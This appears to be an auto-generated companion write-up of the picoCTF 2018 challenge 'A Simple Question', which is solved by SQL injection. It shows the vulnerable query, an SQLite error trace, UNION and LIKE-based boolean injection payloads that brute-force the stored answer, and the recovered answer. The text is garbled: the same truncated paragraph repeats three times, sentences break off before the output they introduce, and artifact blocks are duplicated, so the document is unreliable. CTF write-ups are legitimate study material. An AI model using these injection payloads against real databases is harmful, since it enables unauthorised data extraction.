# A Simple Question

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4DBE1921B1F2805`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/A Simple Question.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/A%20Simple%20Question.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** picoCTF
**Difficulty:** 

## Description

There is a website running at http://2018shell3.picoctf.com:15987 (link). Try to see if you can answer its question.

## Concept

There is a website running at http://2018shell3.picoctf.com:15987 (link). Try to see if you can answer its question.

## Objective

Reproduce the documented solution for A Simple Question and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python

## Phases

### exploitation: Solution:

We are presented with a web form which contains a single question: "What is the answer?". If we attempt to provide an arbitrary answer such as "42", we receive the following response: This looks like it's inviting SQL injection, so we enter "'" and confirm this suspicion: Trying various inputs brings us finally to the following one: Which outputs: Playing around a bit more shows that we will need to use a boolean based injection attack. For example, sending: Will result in: But, sending: Will re

Documented artifact:
SQL query: SELECT * FROM answers WHERE answer='42'

Wrong.

**Expected:** ' union SELECT answer from answers where answer like '%
...
' union SELECT answer from answers where answer like '4%
...
' union SELECT answer from answers where answer like '5%
...
41andsixsixths
41Andsixsixths

### exploitation: Solution: (command 2)

We are presented with a web form which contains a single question: "What is the answer?". If we attempt to provide an arbitrary answer such as "42", we receive the following response: This looks like it's inviting SQL injection, so we enter "'" and confirm this suspicion: Trying various inputs brings us finally to the following one: Which outputs: Playing around a bit more shows that we will need to use a boolean based injection attack. For example, sending: Will result in: But, sending: Will re

Documented artifact:
SQL query: SELECT * FROM answers WHERE answer='''

Warning: SQLite3::query(): Unable to prepare statement: 1, unrecognized token: "'''" in /problems/a-simple-question_1_38a5203a4bf2b6a7be17ddae277acc80/webroot/answer2.php on line 15

Fatal error: Uncaught Error: Call to a member function fetchArray() on boolean in /problems/a-simple-question_1_38a5203a4bf2b6a7be17ddae277acc80/webroot/answer2.php:17 Stack trace: #0 {main} thrown in /problems/a-simple-question_1_38a5203a4bf2b6a7be17ddae277acc80/webroot/answer2.php on line 17

**Expected:** ' union SELECT answer from answers where answer like '%
...
' union SELECT answer from answers where answer like '4%
...
' union SELECT answer from answers where answer like '5%
...
41andsixsixths
41Andsixsixths

### exploitation: Solution: (command 3)

We are presented with a web form which contains a single question: "What is the answer?". If we attempt to provide an arbitrary answer such as "42", we receive the following response: This looks like it's inviting SQL injection, so we enter "'" and confirm this suspicion: Trying various inputs brings us finally to the following one: Which outputs: Playing around a bit more shows that we will need to use a boolean based injection attack. For example, sending: Will result in: But, sending: Will re

Documented artifact:
SQL query: SELECT * FROM answers WHERE answer='' union SELECT answer from answers where answer like '%'

You are so close.

**Expected:** ' union SELECT answer from answers where answer like '%
...
' union SELECT answer from answers where answer like '4%
...
' union SELECT answer from answers where answer like '5%
...
41andsixsixths
41Andsixsixths

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/A Simple Question.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/A%20Simple%20Question.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
